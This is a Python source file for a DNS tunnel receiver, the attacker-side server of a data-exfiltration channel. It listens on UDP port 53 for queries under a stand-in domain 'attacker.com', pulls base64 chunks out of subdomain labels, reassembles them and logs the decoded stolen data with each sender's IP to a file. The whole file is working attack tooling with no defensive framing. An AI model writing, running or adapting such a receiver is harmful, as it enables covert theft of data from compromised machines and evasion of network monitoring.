# dns_server.py - DNS tunnel receiver
import socket
import threading
import base64
import json
import binascii
from datetime import datetime

class DNSTunnelServer:
    def __init__(self, domain='attacker.com', port=53):
        self.domain = domain
        self.port = port
        self.captured = []
        self.lock = threading.Lock()
        self.running = False
        
    def start(self):
        self.running = True
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.socket.bind(('0.0.0.0', self.port))
        
        print(f'[DNS] Listening on port {self.port} for domain {self.domain}')
        
        while self.running:
            try:
                data, addr = self.socket.recvfrom(1024)
                threading.Thread(target=self._handle_packet, args=(data, addr)).start()
            except Exception as e:
                print(f'[DNS] Error: {e}')
    
    def _handle_packet(self, data, addr):
        try:
            # Parse DNS query
            # Simplified: extract subdomain from query
            query = self._extract_query(data)
            if query and query.endswith(self.domain):
                # Extract tunnel data
                subdomain = query.replace(f'.{self.domain}', '')
                parts = subdomain.split('.')
                
                if len(parts) >= 4:
                    chunk_data = parts[0]
                    chunk_index = int(parts[1])
                    total_chunks = int(parts[2])
                    tunnel_id = parts[3]
                    
                    # Store chunk
                    with self.lock:
                        self.captured.append({
                            'tunnel_id': tunnel_id,
                            'chunk_index': chunk_index,
                            'total_chunks': total_chunks,
                            'data': chunk_data,
                            'ip': addr[0],
                            'timestamp': datetime.now().isoformat()
                        })
                    
                    # Reassemble if complete
                    self._try_reassemble(tunnel_id, total_chunks)
        except Exception as e:
            print(f'[DNS] Error handling packet: {e}')
    
    def _extract_query(self, data):
        # Simple DNS query extraction (very simplified)
        try:
            # Skip header (12 bytes)
            offset = 12
            query = ''
            while True:
                length = data[offset]
                if length == 0:
                    break
                offset += 1
                query += data[offset:offset+length].decode()
                offset += length
                if offset >= len(data):
                    break
            return query
        except:
            return None
    
    def _try_reassemble(self, tunnel_id, total_chunks):
        with self.lock:
            chunks = [c for c in self.captured 
                      if c['tunnel_id'] == tunnel_id]
            
            if len(chunks) >= total_chunks:
                # Sort and assemble
                chunks.sort(key=lambda x: x['chunk_index'])
                assembled = ''.join(c['data'] for c in chunks)
                
                try:
                    # Try base64 decode
                    decoded = base64.b64decode(assembled)
                    data = json.loads(decoded)
                    print(f'[DNS] ✅ Captured: {data}')
                    
                    # Save to file
                    with open('dns_captured.json', 'a') as f:
                        json.dump({
                            'timestamp': datetime.now().isoformat(),
                            'data': data
                        }, f)
                        f.write('\n')
                    
                    # Remove reassembled chunks
                    for c in chunks:
                        self.captured.remove(c)
                        
                except Exception as e:
                    print(f'[DNS] Reassembly error: {e}')
    
    def stop(self):
        self.running = False
        self.socket.close()

# Usage
if __name__ == '__main__':
    server = DNSTunnelServer(domain='attacker.com')
    try:
        server.start()
    except KeyboardInterrupt:
        server.stop()
        print('[DNS] Server stopped')
